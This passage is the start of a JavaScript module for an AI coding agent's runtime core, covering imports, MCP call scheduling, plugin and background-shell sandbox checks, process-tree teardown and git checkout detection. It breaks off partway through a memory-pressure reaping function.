import {
  withModelInputDiagnostics,
  recordLogicalModelInput,
  MODEL_INPUT_PLAN,
  MODEL_INPUT_TOOLS,
  registerModelInputProtocol,
  MODEL_INPUT_USAGE_CALL,
} from "../lib/model-input-diagnostics.js";
import {
  createReadTelemetryProjection,
  projectProviderToolResults,
} from "../lib/provider-tool-result-projection.js";
import {
  projectMessagesWithTaskBinding,
  getTaskCompactionBindings,
} from "./message-roles.js";
import {
  providerFetch,
  hasFormalBudgetProviderScope,
  requireUnscopedToolExecution,
} from "../lib/formal-budget-provider-scope.js";
import { isFormalBudgetError } from "../lib/formal-budget-errors.js";
import {
  createNativeDeliveryRecovery,
  createDeliveryCheckpoint,
  summarizeNativeModelResponse,
} from "../lib/native-delivery-recovery.js";
import { verifyDelivery } from "../lib/workspace-delivery-receipt.js";
import { withProviderRequestAdmission } from "../lib/provider-request-admission.js";
import {
  FORMAL_QUALITY_ALLOWED_FILES_ENV,
  FORMAL_QUALITY_FILE_TOOLS,
  formalQualityAllowedFiles,
  isFormalQualityHermeticRuntime,
} from "../lib/formal-quality-eval-runtime.js";
import { normalizeOllamaBaseUrl } from "../lib/ollama-base-url.js";
import { ollamaProviderFetch } from "../lib/ollama-provider-fetch.js";
import {
  normalizeProviderBaseUrl,
  openAICompatibleBaseUrl,
} from "../lib/provider-protocol.js";
import {
  BUILT_IN_PROVIDERS,
  resolveProviderDefinition,
} from "../lib/llm-providers.js";
import { resolveLlmConnection } from "../lib/llm-connection-resolution.js";
/**
 * Agent Core — transport-independent agentic logic
 *
 * Canonical location (Phase 6b of the CLI Runtime Convergence roadmap,
 * 2026-04-09). Previously lived at `../lib/agent-core.js`; that path is
 * retained as an `@deprecated` re-export shim for backwards compatibility.
 *
 * Key exports:
 *  - AGENT_TOOLS          — OpenAI function-calling tool definitions
 *  - getBaseSystemPrompt  — system prompt generator
 *  - executeTool          — tool execution with plan-mode + hook pipeline
 *  - chatWithTools        — LLM call with tool definitions injected
 *  - agentLoop            — async generator yielding structured events
 *  - formatToolArgs       — human-readable tool argument formatting
 */

import fs from "fs";
import { setTimeout as delay } from "node:timers/promises";
import { isDeepStrictEqual } from "node:util";
import { isUtf8 } from "node:buffer";
import {
  _isNonNegativeSafeInteger,
  _providerUsageCount,
  _optionalProviderUsageCount,
  _hasCompleteProviderUsage,
  _providerReceiptId,
  _anthropicInitState,
  _anthropicReduceLine,
  _anthropicFinalize,
  _openaiCachedTokens,
  _openaiInitState,
  _openaiReduceLine,
  _openaiFinalize,
} from "./provider-stream-state.js";
export {
  _accumulateAnthropicStream,
  _accumulateOpenAIStream,
} from "./provider-stream-state.js";

import path from "path";
import { textFileDecoder, textFileVersion } from "../lib/text-file-encoding.js";
import {
  buildReadFilePage,
  changedReadVersion,
  projectFileReadProgress,
  MAX_READ_FILE_BYTES,
  READ_FILE_TIMEOUT_MS,
  readBatchPageMaxChars,
  readRegularFileForPages,
  readLargeTextPage,
  withFileReadDeadline,
  buildReadFileOutline,
} from "../lib/read-file-page.js";
import { ReadFileLoopGuard } from "../lib/read-file-loop-guard.js";
const CONTEXT_WINDOW_OBSERVATION = Symbol("context-window-observation");
const READ_FILE_REQUEST_CONTEXT = Symbol("read-file-request-context");
import { gitToolInputError } from "../lib/git-tool-input.js";
import {
  parseToolArguments,
  projectRejectedToolArguments,
  TOOL_ARGUMENTS_INVALID_CODE,
} from "./tool-argument-recovery.js";
import { shellOutputPage, shellOutputPreview } from "../lib/shell-output.js";
import {
  boundedToolResultText,
  boundedCommandOutput,
  safeHostToolResultForModel,
  registerHostToolOutput,
  copyHostToolOutputIdentity,
} from "../lib/tool-result-preview.js";
import {
  DEFAULT_CODING_GUIDANCE,
  hasDefaultCodingGuidance,
  projectCodingToolGuidance,
  CODING_CHANGE_REVIEW_PROMPT,
} from "../lib/coding-task-guidance.js";
import {
  CodingChangeReviewContext,
  changeReviewBudgetNotice,
  changeReviewBudgetInsufficientError,
  canReserveChangeReview,
} from "../lib/coding-change-review-context.js";
import { RemoteReadLoopGuard } from "../lib/remote-read-loop-guard.js";
import {
  isPrActionRequest,
  PR_ACTION_GUIDANCE,
  PR_INVESTIGATION_LIMIT,
  PR_INVESTIGATION_EXIT_GUIDANCE,
} from "../lib/pr-investigation-policy.js";
import {
  findExplicitPrCloseIntent,
  prCloseActionDirective,
} from "../lib/pr-close-intent.js";
import {
  TaskProgressTracker,
  TASK_RECOVERY_TOOLS,
} from "../lib/task-progress-tracker.js";
import { TOOL_RECOVERY_PAUSED_CODE } from "../lib/tool-recovery-result.js";
import { haiku55ThinkingParams } from "../lib/provider-options.js";
import {
  projectUsagePricingContext,
  projectEnvelopePricingContext,
  preserveRequestedServiceTierEvidence,
} from "../lib/usage-pricing-context.js";
import broker from "../lib/process-execution-broker/index.js";
import os from "os";
import { createHash, randomUUID } from "node:crypto";
import { createRequire } from "node:module";
import skillInvocationReceipt from "@chainlesschain/session-core/skill-invocation-receipt";
import { isProxy } from "node:util/types";
import {
  captureAgentEvolutionIngress,
  getAgentModelRequestReceipt,
} from "../lib/evolution/agent-evolution-ingress.js";
import {
  assertSkillRuntimeAdmission,
  captureSkillRuntimeDependencies,
} from "../lib/evolution/skill-runtime-revalidation.js";
import { isEvolutionIngressFailure } from "../lib/model-failure-policy.js";

const { startSkillInvocation, settleSkillInvocation } = skillInvocationReceipt;
const { carryInheritedWindowsPath } = createRequire(import.meta.url)(
  "../lib/process-execution-broker/windows-inherited-path.cjs",
);
import sharedCodingAgentPolicy from "./coding-agent-policy.cjs";
import sharedShellPolicy from "./coding-agent-shell-policy.cjs";
import sharedPermissionRules from "../lib/permission-rules.cjs";
import { permissionRulesProviderAuthority } from "../lib/permission-authority.js";
import {
  captureHostToolPolicyAuthority,
  hostToolPolicyAuthorityForChild,
} from "../lib/host-tool-policy-authority.js";
import sharedSettingsHooks from "../lib/settings-hooks.cjs";
import sharedHookEvents from "../lib/settings-hook-events.js";
import {
  resolveAgentOutputBudget,
  resolveModelCapabilityProfile,
  resolveModelServiceTier,
} from "../lib/model-capabilities.js";
import {
  createOpenAIResponsesBody,
  createOpenAIResponsesReasoning,
  createOpenAIResponsesStreamState,
  finalizeOpenAIResponsesStream,
  normalizeOpenAIResponsesResponse,
  reduceOpenAIResponsesStreamLine,
} from "../lib/openai-responses.js";
import { applyCredentialProxy } from "../lib/credential-proxy.js";
import {
  commitShellApprovalSideEffects,
  createShellExecutionDescriptor,
  evaluateShellCommandWithApproval,
  snapshotShellExecutionArgs,
} from "../lib/shell-approval.js";
import { describeBackgroundCommand } from "../lib/terminal-context.js";
import { buildTelemetryAttributes } from "../lib/telemetry-ids.js";
import {
  workspaceRootsFor,
  pickRootForFile,
  mergeWorkspaceSymbolResults,
} from "../lib/lsp/workspace-roots.js";
import { getPlanModeManager } from "../lib/plan-mode.js";
import { CLISkillLoader } from "../lib/skill-loader.js";
import { routeSkillDescriptors } from "../lib/skill-retrieval-router.js";
import { captureSkillDecisionRuntime } from "../lib/decision-layer/runtime.js";
import { resolveSkillOutcomeAuthority } from "../lib/skill-outcome-authority.js";
import {
  captureSkillVectorAuthority,
  unavailableSkillVectorEvidence,
} from "../lib/skill-vector-authority.js";
import {
  admitSkillPrompt,
  debitSkillPromptBudget,
  resolveSkillLimits,
} from "../lib/skill-budget.js";
import { detectPython } from "../lib/cli-anything-bridge.js";
import { findProjectRoot, loadProjectConfig } from "../lib/project-detector.js";
import { SubAgentContext } from "../lib/sub-agent-context.js";
import {
  createLegacyAgentToolRegistry,
  getRuntimeToolDescriptorByCommand,
  getRuntimeToolDescriptor,
} from "../tools/legacy-agent-tools.js";
import {
  getCodingAgentFunctionToolDefinitions,
  listCodingAgentToolNames,
  getCodingAgentToolPolicy,
} from "./coding-agent-contract.js";
import { createToolContext } from "../tools/tool-context.js";
import { createToolTelemetryRecord } from "../tools/tool-telemetry.js";
import {
  isAbortError,
  raceWithAbort,
  throwIfAborted,
} from "../lib/abort-utils.js";
import {
  classifyEditReplay,
  editIdempotencyKey,
  EDIT_REPLAY,
} from "../lib/idempotency.js";
import { buildSearchCommand } from "../lib/search-command.js";
import { discoverCommands } from "../lib/slash-commands.js";
import {
  closestLkChatModels,
  resolveLkBackupConnection,
} from "../lib/llm-channel-presets.js";
import {
  CHAT_COMPLETIONS_STREAM_FAILED,
  cancelProviderStreamReader,
  createModelResponseTimeout,
  isEarlyLkUpstreamError,
  isLkUnsettledResponseFailure,
  isModelResponseTimeout,
  isRetryableStreamError,
  providerStreamErrorDetails,
  STREAM_RETRY_BASE_MS,
  resolveLkOutageRetryDelay,
  resolveLkOutageRetryInterval,
  resolveLkOutageRetryLimit,
  resolveStreamRetryMax,
  captureStreamRetryMetadata,
  attachStreamRetryMetadata,
  classifyStreamRetryReason,
  resolveStreamRetryDelay,
  waitForStreamRetry,
} from "../lib/stream-retry.js";
import {
  markProviderConnectFailure,
  markUnknownProviderOutcome,
  providerRequestWasNotSent,
  snapshotProviderFailure,
} from "../lib/transport-error-details.js";
import {
  annotateLines,
  replaceByHash,
  snippetAround,
} from "../lib/hashline.js";
import {
  hasImageContent,
  toOllamaMessages,
  imageUrlBlockToAnthropic,
} from "../lib/image-input.js";
import {
  executeToolSearch,
  gateDeferredMcpCall,
  projectMcpToolDefinitions,
} from "./mcp-tool-search.js";
import {
  emitHooksV2Event,
  executeHooksV2Event,
} from "../lib/hooks-v2-producers.js";
import {
  admitTool,
  buildToolAttribution,
} from "../lib/agent-tool-admission.js";
import { captureAgentExecutionPolicy } from "../lib/agent-execution-policy.js";
import { ephemeralWorktreeConsumerRefusal } from "../lib/ephemeral-worktree-scope.js";
import {
  COMPACTION_CONTEXT_REFRESH_ERROR,
  refreshCompactionHostContext,
} from "./compaction-host-context.js";
import {
  assertMcpCatalogBinding,
  captureMcpToolCatalog,
  mergeMcpToolCatalog,
  projectMcpToolCatalog,
  readMcpToolCatalog,
  restrictMcpToolCatalog,
} from "../lib/mcp-tool-catalog-authority.js";
import {
  evaluateUnattendedToolAction,
  evaluateUnattendedGitAction,
  evaluateUnattendedShellAction,
} from "../lib/unattended-action-policy.js";
import {
  formatProviderHttpError,
  createProviderResponseError,
  isProviderModelUnavailable,
} from "../lib/provider-http-error.js";
import { isTerminalModelFailure } from "../lib/model-failure-policy.js";
import { buildPermissionDecision } from "../lib/permission-decision.js";
import { permissionProfileDigest } from "../lib/permission-profile.js";
import {
  modelDecisionTaskEvent,
  normalizeModelDecision,
  readModelFallback,
} from "../lib/model-decision.js";
import {
  canonicalReadExclusions,
  resolveSandboxPolicyPath,
  resolveSandboxPolicyPathAsync,
} from "../lib/agent-sandbox.js";
import {
  beginManagedToolCheckpoint,
  managedToolCheckpointBinding,
  settleManagedToolCheckpoint,
} from "../lib/managed-tool-checkpoint.js";
import { sessionBudgetAdmissionError } from "../lib/session-budget-production-root.js";
import { contextEvidence } from "../lib/context-evidence.js";
import { projectRuntimeTokenUsage } from "../lib/runtime-usage-ledger.js";
import {
  createMcpCallLedger,
  McpEffect,
  snapshotMcpJsonRpcInput,
} from "../lib/mcp-call-ledger.js";
import {
  admitMcpToolResult,
  isMcpToolResultAdmissionError,
} from "../lib/mcp-tool-result.js";
import {
  MCP_OUTCOME_UNKNOWN_CODE,
  markMcpLedgerOutcomeUnknown,
} from "../lib/mcp-ledger-recovery-admission.js";
import {
  createHostOwnedMcpEffectContract,
  createMcpConflictScheduler,
} from "../lib/mcp-conflict-scheduler.js";
import {
  buildExtractiveHandoff,
  formatStructuredHandoff,
} from "../harness/structured-handoff.js";
import { isMcpRpcError } from "../harness/mcp-client.js";
import {
  projectCanonicalResumeMessages,
  markRuntimeOnlySessionMessage,
  isRuntimeOnlySessionMessage,
  encodePersistedMessage,
} from "../lib/session-message-provenance.js";
import { releaseOldLiveSessionResults } from "../lib/session-runtime-retention.js";
import {
  pathMatchesOpenedFileIdentitySync,
  sameOpenedFileIdentity,
} from "../lib/packer/file-identity.js";

export { formatProviderHttpError };

/**
 * Names of MCP servers currently mounted by an in-flight run_skill call.
 * Populated by run_skill before invoking the handler and cleared in
 * the finally block. Exposed via getActiveMcpServers() so external
 * observers (web panel, future LLM prompt builders) can render only
 * the tools that are actually live for this session.
 */
const _activeMcpServers = new Set();
export function getActiveMcpServers() {
  return new Set(_activeMcpServers);
}

// Direct executeTool callers do not pass agentLoop's run-scoped scheduler.
// Share a bounded scheduler per MCP client so two concurrent calls cannot each
// create a private lock and accidentally bypass unknown/write serialization.
const _directMcpSchedulers = new WeakMap();
function directMcpConflictScheduler(mcpClient) {
  if (
    (typeof mcpClient !== "object" || mcpClient === null) &&
    typeof mcpClient !== "function"
  ) {
    return createMcpConflictScheduler({ maxActive: 1 });
  }
  let scheduler = _directMcpSchedulers.get(mcpClient);
  if (!scheduler) {
    scheduler = createMcpConflictScheduler();
    _directMcpSchedulers.set(mcpClient, scheduler);
  }
  return scheduler;
}

const { isDangerousGitCommand, isReadOnlyGitCommand, normalizeGitCommand } =
  sharedCodingAgentPolicy;
const { evaluateShellCommandPolicy } = sharedShellPolicy;
const { evaluatePermissionRules } = sharedPermissionRules;
const { umbrellaFor } = sharedSettingsHooks;
const { runObserveHooks, aggregateContext } = sharedHookEvents;

const searchProcessRunner = broker.execSync.bind(broker);
const runCodeProcessRunner = broker.execFileSync.bind(broker);

export const _agentToolProcessDeps = {
  runSearch: searchProcessRunner,
  runCode: runCodeProcessRunner,
};

function runSearchProcess(command, options = {}) {
  return _agentToolProcessDeps.runSearch(command, {
    ...options,
    origin: "agent-core:search-files",
    policy: "allow",
    scope: "agent-core",
  });
}

function runCodeProcess(file, args, options = {}, origin = "run-code") {
  return _agentToolProcessDeps.runCode(file, args, {
    ...options,
    origin: `agent-core:${origin}`,
    policy: "allow",
    scope: "agent-core",
    shell: false,
  });
}

function collectWorkspacePluginBinSandboxPolicy(
  pluginBin,
  workspaceCwd,
  executionCwd = workspaceCwd,
) {
  const resolvedWorkspaceCwd = path.resolve(workspaceCwd);
  const pluginPolicyBoundaries = new Set();
  for (const policyCwd of new Set([
    resolvedWorkspaceCwd,
    path.resolve(executionCwd),
  ])) {
    const observedPolicy = pluginBin.collectPluginBinSandboxPolicy({
      cwd: policyCwd,
    });
    for (const boundary of observedPolicy?.requiredBoundaries || []) {
      pluginPolicyBoundaries.add(boundary);
    }
  }
  return pluginBin.pinPluginBinSandboxPolicy(
    { requiredBoundaries: [...pluginPolicyBoundaries] },
    { cwd: resolvedWorkspaceCwd },
  );
}

function projectPluginBinInvocationAuthority(invocation) {
  if (!invocation) return null;
  const identity = invocation.executableIdentity || {};
  return {
    command: invocation.command || null,
    runtime: invocation.runtime || null,
    shell: invocation.shell === true,
    pluginId: invocation.pluginId || null,
    pluginVersion: invocation.pluginVersion || null,
    pluginSource: invocation.pluginSource || null,
    scope: invocation.scope || null,
    binName: invocation.binName || null,
    binPath: invocation.binPath || null,
    pluginRoot: invocation.pluginRoot || null,
    args: Array.isArray(invocation.args) ? [...invocation.args] : [],
    requiredBoundaries: [
      ...(invocation.sandboxPolicy?.requiredBoundaries || []),
    ].sort(),
    executableIdentity: {
      realPath: identity.realPath || null,
      sha256: identity.sha256 || null,
      bytes: identity.bytes ?? null,
      dev: identity.dev ?? null,
      ino: identity.ino ?? null,
      mtimeMs: identity.mtimeMs ?? null,
      mode: identity.mode ?? null,
    },
  };
}

function rethrowRunCodeSandboxFailure(error) {
  if (
    error?.sandboxFailClosed === true ||
    (typeof error?.code === "string" &&
      error.code.startsWith("ERR_PROCESS_SANDBOX"))
  ) {
    throw error;
  }
}

function createPythonInterpreterProbeSandboxFailure(sandboxPolicy) {
  const requiredBoundaries = [...(sandboxPolicy?.requiredBoundaries || [])];
  const error = new Error(
    `Python interpreter discovery cannot run without its required sandbox boundaries: ${requiredBoundaries.join(", ")}`,
  );
  error.code = "ERR_PROCESS_SANDBOX_BOUNDARY_UNSATISFIED";
  error.sandboxReason = "python_interpreter_probe_requires_sandbox";
  error.sandboxFailClosed = true;
  error.requiredBoundaries = requiredBoundaries;
  error.actualGuarantees = [];
  error.missingBoundaries = [...requiredBoundaries];
  error.sandboxBackend = null;
  error.sandboxCandidateBackend = null;
  return error;
}

function createBackgroundShellSandboxFailure(
  reason,
  message,
  sandboxPolicy,
  cause = null,
) {
  const requiredBoundaries = [...(sandboxPolicy?.requiredBoundaries || [])];
  const error = new Error(message);
  error.code = "ERR_PROCESS_SANDBOX_BOUNDARY_UNSATISFIED";
  error.sandboxReason = reason;
  error.sandboxFailClosed = true;
  error.requiredBoundaries = requiredBoundaries;
  error.actualGuarantees = [];
  error.missingBoundaries = [...requiredBoundaries];
  error.sandboxBackend = null;
  error.sandboxCandidateBackend = "linux-bwrap-workspace";
  if (cause) error.cause = cause;
  return error;
}

function resolveBackgroundShellWorkspacePaths(
  trustedWorkspaceRoot,
  requestedCwd,
  sandboxPolicy,
) {
  if (
    typeof trustedWorkspaceRoot !== "string" ||
    !trustedWorkspaceRoot ||
    trustedWorkspaceRoot.includes("\0") ||
    !path.isAbsolute(trustedWorkspaceRoot)
  ) {
    throw createBackgroundShellSandboxFailure(
      "background_workspace_root_untrusted",
      "Background shell strong sandbox requires an absolute trusted host workspace root",
      sandboxPolicy,
    );
  }
  const workspaceRoot = path.resolve(trustedWorkspaceRoot);
  let workingDirectory = workspaceRoot;
  if (
    requestedCwd !== undefined &&
    requestedCwd !== null &&
    requestedCwd !== ""
  ) {
    if (typeof requestedCwd !== "string" || requestedCwd.includes("\0")) {
      throw createBackgroundShellSandboxFailure(
        "background_working_directory_untrusted",
        "Background shell strong sandbox cwd must be a trusted path string",
        sandboxPolicy,
      );
    }
    workingDirectory = path.isAbsolute(requestedCwd)
      ? path.resolve(requestedCwd)
      : path.resolve(workspaceRoot, requestedCwd);
  }
  const relative = path.relative(workspaceRoot, workingDirectory);
  if (
    relative === ".." ||
    relative.startsWith(`..${path.sep}`) ||
    path.isAbsolute(relative)
  ) {
    throw createBackgroundShellSandboxFailure(
      "background_working_directory_escape",
      "Background shell strong sandbox cwd escapes the trusted host workspace root",
      sandboxPolicy,
    );
  }
  return { workspaceRoot, workingDirectory };
}

// ─── Background shell tasks ────────────────────────────────────────────────
//
// run_shell remains synchronous by default for compatibility. Persistent
// stream hosts opt into an async foreground path so commands cannot block the
// session heartbeat or protocol pump. When the model passes
// run_in_background:true the command is spawned instead, returns a task_id
// immediately, and streams its output into this registry. The agent then polls
// completion + incremental output via the check_shell tool — the
// run_in_background + BashOutput pattern from Claude Code.
//
// In-memory, process-lifetime: a task_id is only valid within the agent process
// that spawned it, which is exactly the polling window (one REPL session / one
// headless run). Buffers are bounded (MAX_BG_BUFFER per stream, tail-retained)
// so a chatty long task can't exhaust memory.
const MAX_BG_BUFFER = 1024 * 1024; // 1 MB retained tail per stream
const _backgroundShellTasks = new Map();
let _backgroundTaskSeq = 0;

function _runForegroundProcessAsync(file, args, options) {
  return new Promise((resolve, reject) => {
    try {
      broker.execFile(file, args, options, (error, stdout, stderr) => {
        if (error) {
          reject(error);
          return;
        }
        resolve({ stdout: stdout ?? "", stderr: stderr ?? "" });
      });
    } catch (error) {
      reject(error);
    }
  });
}

function _newBgStream() {
  return { buf: "", total: 0, dropped: 0, cursor: 0 };
}

function _appendBgStream(stream, text) {
  stream.buf += text;
  stream.total += text.length;
  if (stream.buf.length > MAX_BG_BUFFER) {
    const over = stream.buf.length - MAX_BG_BUFFER;
    stream.buf = stream.buf.slice(over);
    stream.dropped += over;
  }
}

// Read one bounded page and advance only past returned text. When the cursor
// points into a region already dropped from the retained tail, report that gap
// separately; unread retained text remains available on the next poll.
function _readBgStream(stream, budget) {
  const bufStart = stream.total - stream.buf.length;
  let from = stream.cursor;
  let droppedGap = 0;
  if (from < bufStart) {
    droppedGap = bufStart - from;
    from = bufStart;
  }
  const page = shellOutputPage(stream.buf.slice(from - bufStart), budget);
  stream.cursor = from + page.text.length;
  return { ...page, droppedGap };
}

/**
 * Snapshot of background shell tasks (for REPL/host status surfaces AND the
 * model-facing `check_shell { list:true }` tool).
 *
 * P1-2 (terminal-context): the `command` string can carry an inline secret
 * (`FOO=token cmd`, `curl -H "Authorization: Bearer …"`); this list is shown to
 * the model and rendered in `/tasks`, so run it through
 * `describeBackgroundCommand` to secret-redact the command and expose the PID.
 * The task's own lifecycle `status` (running/exited/failed/error) is preserved
 * — that is distinct from a health check, so it is NOT replaced. `stoppable` is
 * gated on the task still running (a valid pid alone doesn't make a dead task
 * stoppable).
 * @returns {Array<{id:string,status:string,command:string,pid:number|null,
 *   stoppable:boolean,exitCode:number|null,startedAt:string,endedAt:string}>}
 */
export function listBackgroundShellTasks() {
  return Array.from(_backgroundShellTasks.values()).map((t) => {
    const desc = describeBackgroundCommand({
      command: t.command,
      pid: t.child?.pid,
    });
    return {
      id: t.id,
      ...(t.sessionId ? { sessionId: t.sessionId } : {}),
      status: t.status,
      command: desc.command, // P1-2: secret-redacted
      pid: desc.pid, // P1-2: PID surfaced
      stoppable: t.status === "running" && desc.stoppable,
      exitCode: t.exitCode,
      startedAt: t.startedAt,
      endedAt: t.endedAt,
    };
  });
}

// Kill a background task's whole process tree. Because tasks are spawned with
// shell:true, the child is a shell whose real command runs as a grandchild — a
// plain child.kill() on POSIX only signals the shell (and often orphans the
// command), so a backgrounded `npm run dev` would survive. POSIX: the task is
// spawned detached (its own process group), so signal the group via the
// negative pid. Windows: `taskkill /T` walks and kills the whole tree.
// Returns true if a running task was signalled.
// Release the parent-side handles of a background task's child: the stdout/
// stderr PIPES (ref'd — on their own they keep the event loop alive) and the
// process handle. Called once a task is terminal or has been signalled to die,
// so a still-draining or slowly-dying child can never pin the process past a
// teardown. In production the agent's own REPL/run loop holds the loop open, so
// this changes nothing there; in the vitest forks pool nothing else does, and a
// SIGTERM'd-but-not-yet-dead child was tripping the worker-terminate deadline
// (the POSIX-only "Timeout terminating forks worker / Worker exited
// unexpectedly" unit-shard flake). Idempotent + best-effort.
function _releaseBgChildHandles(task) {
  const child = task?.child;
  if (!child) return;
  try {
    child.stdout?.destroy();
  } catch {
    /* noop */
  }
  try {
    child.stderr?.destroy();
  } catch {
    /* noop */
  }
  try {
    child.unref?.();
  } catch {
    /* noop */
  }
}

const backgroundTaskRunner = broker.spawn.bind(broker);
const backgroundTaskSyncRunner = broker.spawnSync.bind(broker);
const backgroundTaskContractIssuer =
  typeof broker.issueLinuxWorkspaceSandboxExecutionContract === "function"
    ? broker.issueLinuxWorkspaceSandboxExecutionContract.bind(broker)
    : null;

export const _backgroundProcessDeps = {
  run: backgroundTaskRunner,
  runSync: backgroundTaskSyncRunner,
  issueLinuxWorkspaceSandboxExecutionContract: backgroundTaskContractIssuer,
  platform: () => process.platform,
};

export function _runBackgroundTaskkill(pid, { sync = false } = {}) {
  const args = ["/pid", String(pid), "/T", "/F"];
  const options = {
    windowsHide: true,
    origin: "agent-core:background-taskkill",
    policy: "allow",
    scope: "agent-core",
  };
  return sync
    ? _backgroundProcessDeps.runSync("taskkill", args, options)
    : _backgroundProcessDeps.run("taskkill", args, options);
}

const gitProcessRunner = broker.spawnSync.bind(broker);

export const _gitProcessDeps = {
  run: gitProcessRunner,
};

function canonicalGitMetadataPath(value) {
  const resolved = path.resolve(String(value || "").trim());
  try {
    const real = fs.realpathSync.native(resolved);
    return process.platform === "win32" ? real.toLowerCase() : real;
  } catch {
    return null;
  }
}

/**
 * Distinguish the primary checkout from a linked worktree using Git's own
 * metadata paths. Unknown/non-repository locations are deliberately not
 * treated as linked worktrees.
 */
export function classifyGitCheckout(cwd) {
  const query = (argument) => {
    const result = _gitProcessDeps.run(
      "git",
      ["rev-parse", "--path-format=absolute", argument],
      {
        cwd,
        encoding: "utf8",
        timeout: 10000,
        windowsHide: true,
        origin: "agent-core:git-checkout-authority",
        policy: "allow",
        scope: "agent-core",
      },
    );
    if (result?.error || result?.status !== 0) return null;
    return canonicalGitMetadataPath(result.stdout);
  };
  const gitDirectory = query("--git-dir");
  const commonDirectory = query("--git-common-dir");
  if (!gitDirectory || !commonDirectory) return "unknown";
  return gitDirectory === commonDirectory ? "primary" : "linked";
}

function _killTask(task) {
  const child = task?.child;
  if (!child || child.killed || task?.status !== "running") return false;
  try {
    if (task.sandboxManagedTree === true) {
      // Linux generic launches are never detached. Bubblewrap owns the private
      // PID namespace and runs with --die-with-parent/--new-session, so killing
      // the Broker child reaps the complete sandbox tree.
      child.kill("SIGTERM");
    } else if (process.platform === "win32") {
      if (child.pid) {
        const tk = _runBackgroundTaskkill(child.pid);
        const fallbackDirectKill = () => {
          try {
            if (!child.killed) child.kill("SIGKILL");
          } catch {
            /* already dead */
          }
        };
        // A launch failure emits 'error'; a permissions/policy failure instead
        // launches taskkill successfully and exits non-zero. Both must fall
        // back or the background command remains alive while teardown reports
        // success.
        tk.once("error", fallbackDirectKill);
        tk.once("close", (code) => {
          if (code !== 0) fallbackDirectKill();
        });
      } else {
        child.kill();
      }
    } else if (child.pid) {
      // Negative pid → signal the whole process group (requires detached spawn).
      try {
        process.kill(-child.pid, "SIGTERM");
      } catch (_err) {
        child.kill("SIGTERM");
      }
    } else {
      child.kill("SIGTERM");
    }
    // Drop the ref'd pipe/process handles now — the group signal is away, so a
    // slowly-dying child must not pin the loop while it finishes exiting.
    _releaseBgChildHandles(task);
    return true;
  } catch (_err) {
    return false;
  }
}

/**
 * Kill one background shell task by id (for the user-facing `/tasks kill <id>`).
 * @returns {boolean} true if a running task with that id was signalled
 */
export function killBackgroundShellTask(id) {
  const task = _backgroundShellTasks.get(id);
  if (!task) return false;
  return _killTask(task);
}

/**
 * Kill every still-running background shell task. Callers (REPL exit, headless
 * shutdown) invoke this so a backgrounded `npm run dev` doesn't outlive the
 * agent. Best-effort: kill failures are swallowed.
 * @returns {number} count of tasks signalled
 */
export function killAllBackgroundShellTasks() {
  let killed = 0;
  for (const task of _backgroundShellTasks.values()) {
    if (_killTask(task)) {
      killed += 1;
    }
  }
  return killed;
}

// SYNCHRONOUS whole-tree kill for use inside a process 'exit' / signal handler,
// where only synchronous work runs to completion (the async `spawn`/`taskkill`
// in _killTask would be cut off the instant the process terminates, leaving the
// grandchild orphaned). POSIX signals the process group with SIGKILL; Windows
// uses spawnSync taskkill /T so the shell's children die too.
function _killTaskSync(task) {
  const child = task?.child;
  if (!child || child.killed || task?.status !== "running") return false;
  try {
    if (task.sandboxManagedTree === true) {
      child.kill("SIGKILL");
    } else if (process.platform === "win32") {
      if (child.pid) {
        const killed = _runBackgroundTaskkill(child.pid, { sync: true });
        if (killed.error || killed.status !== 0) {
          // Restricted runners can execute taskkill but receive a non-zero
          // access/policy result. Direct termination is the synchronous
          // last-resort for the child handle we own.
          child.kill("SIGKILL");
        }
      } else {
        child.kill();
      }
    } else if (child.pid) {
      // Negative pid → whole process group (requires the detached spawn above).
      try {
        process.kill(-child.pid, "SIGKILL");
      } catch (_err) {
        child.kill("SIGKILL");
      }
    } else {
      child.kill("SIGKILL");
    }
    _releaseBgChildHandles(task);
    return true;
  } catch (_err) {
    return false;
  }
}

/**
 * Synchronously kill every still-running background shell task. Safe to call
 * from a process 'exit' or signal handler (uses spawnSync/process.kill, not the
 * async spawn path which a terminating process would cut off). This is the
 * orphan-reclaim net for the paths the normal `finally` reaper can't cover: a
 * Ctrl-C / SIGTERM unwinds no `finally`, so without it a backgrounded dev server
 * outlives a killed `cc agent -p`.
 * @returns {number} count of tasks signalled
 */
export function killAllBackgroundShellTasksSync() {
  let killed = 0;
  for (const task of _backgroundShellTasks.values()) {
    if (_killTaskSync(task)) {
      killed += 1;
    }
  }
  return killed;
}

// Install a one-time process 'exit' net that synchronously reaps background
// shell tasks. `finally` blocks (headless/REPL) already reap on normal
// completion, but an explicit process.exit() elsewhere (serve shutdown, the
// headless signal handler that converts Ctrl-C → exit) would otherwise leave a
// backgrounded command orphaned. Installed lazily on the first background task,
// so a process that never backgrounds anything pays nothing.
let _bgExitReaperHooked = false;
function _ensureBgExitReaper() {
  if (_bgExitReaperHooked) return;
  _bgExitReaperHooked = true;
  process.once("exit", () => {
    try {
      killAllBackgroundShellTasksSync();
    } catch {
      /* best-effort teardown on exit */
    }
  });
}

// Idle-reap tuning (Claude-Code 2.1.193 "automatic memory-pressure reaping for
// idle background shell commands"). A running task is a reap candidate when it
// has produced no output for BG_IDLE_REAP_MS AND the system is under memory
// pressure (free/total below BG_MEM_PRESSURE_RATIO). Conservative on purpose:
// idle-but-active tasks and a healthy machine are left alone, and the whole
// behaviour is off when CLAUDE_CODE_DISABLE_BG_SHELL_PRESSURE_REAP=1.
const BG_IDLE_REAP_MS = 5 * 60 * 1000; // 5 min of silence
const BG_MEM_PRESSURE_RATIO = 0.1; // free < 10% of total = pressure

/**
 * Reap idle background shell tasks when the system is under memory pressure, so
 * a forgotten `npm run dev` or a wedged build can't sit on memory indefinitely.
 * No-op on a healthy machine (the pressure gate) or when disabled by env. Deps
 * (now / freemem / totalmem / thresholds) are injectable for tests.
 * @returns {string[]} ids of reaped tasks
 */
export function reapIdleBackgroundShellTasks(deps = {}) {
  if (process.env.CLAUDE_CODE_DISABLE_BG_SHELL_PRESSURE_REAP === "1") return [];
  const now = deps.now || Date.now;
  const freemem = deps.freemem || os.freemem;
  const totalmem = deps.totalmem || os.totalmem;
  const idleMs = deps.idleMs != null ? deps.idleMs : BG_IDLE_REAP_MS;
  const ratio =
    deps.pressureRatio != null ? deps.pressureRatio : BG_MEM_PRESSURE_RATIO;
  const total = totalmem();
  const free = freemem();
  if (!(total > 0) || free / total >= ratio) return []; // healthy → nothing to do
  const t = now();
  const reaped = [];
  for (const task of _backgroundShellTasks.values()) {
    if (task.status !== "running") continue;
    const last = task.lastActivityAt || Date.parse(task.startedAt) || 0;
